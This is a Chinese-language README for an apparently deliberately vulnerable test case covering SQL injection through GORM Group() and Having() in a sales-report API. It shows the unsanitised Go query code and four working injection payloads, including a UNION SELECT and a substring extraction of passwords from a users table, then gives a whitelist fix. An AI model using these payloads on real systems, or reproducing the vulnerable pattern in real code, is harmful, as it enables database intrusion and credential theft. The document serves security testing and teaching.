# SQLInjection05 - GORM Group/Having 注入（无防护）

## 漏洞概述

| 属性 | 值 |
|-----|---|
| 漏洞类型 | SQL 注入 |
| 防护状态 | 无防护 |
| 业务场景 | 报表统计 |
| Sink 方法 | GORM `Group()` + `Having()` |
| 端口 | 8082 |

## 数据流

```
GET /api/reports/sales?group_by=...&having=...
    ↓
internal/handler/sales_controller.go  (SOURCE：直接提取查询参数，无验证)
    ↓ groupBy, having 直接透传
internal/service/sales_service.go     (PROPAGATION：无任何过滤)
    ↓ groupBy, having 直接透传
internal/repository/sales_repository.go
    ↓ db.Group(groupBy).Having(having)  [SINK]
```

## 核心漏洞

GORM 的 `Group()` 和 `Having()` 方法接受字符串参数时**不进行参数化处理**，用户输入直接拼接到 SQL 语句中：

```go
// VULNERABLE - groupBy 和 having 直接来自用户输入
query := sr.db.Model(&model.SalesData{}).
    Select(groupBy + ", SUM(amount) as total").
    Group(groupBy).
    Having(having)
```

生成的 SQL 类似：
```sql
SELECT category, SUM(amount) as total
FROM sales_records
GROUP BY category
HAVING SUM(amount) > 1000
```

当 `groupBy = "category,SLEEP(5)--"` 时生成：
```sql
SELECT category,SLEEP(5)--, SUM(amount) as total
FROM sales_records
GROUP BY category,SLEEP(5)--
HAVING ...
```

## 注入点

| 参数 | 位置 | 注入类型 |
|-----|------|---------|
| `group_by` | `Group()` 方法 | 时间盲注、联合注入 |
| `having` | `Having()` 方法 | 条件注入、联合注入 |

## 测试 Payload

```bash
# 1. group_by 时间盲注
GET /api/reports/sales?group_by=category,SLEEP(5)--&having=1=1

# 2. having 联合注入
GET /api/reports/sales?group_by=category&having=SUM(amount)>0 UNION SELECT password,2 FROM users--

# 3. group_by 布尔注入
GET /api/reports/sales?group_by=category,(SELECT IF(1=1,'a','b'))--&having=1=1

# 4. having 子查询注入
GET /api/reports/sales?group_by=category&having=1=1 AND (SELECT SUBSTRING(password,1,1) FROM users LIMIT 1)='a'
```

## 修复建议

使用字段白名单验证，拒绝不在白名单内的字段名：

```go
// 正确做法：字段白名单
allowedGroupFields := map[string]bool{
    "category": true,
    "region":   true,
    "status":   true,
}
if !allowedGroupFields[groupBy] {
    return nil, errors.New("invalid group_by field")
}

// GORM 安全用法：使用参数化 Having
db.Model(&SalesData{}).
    Select("? , SUM(amount) as total", gorm.Expr(safeGroupBy)).
    Group(safeGroupBy).
    Having("SUM(amount) > ?", minAmount)
```
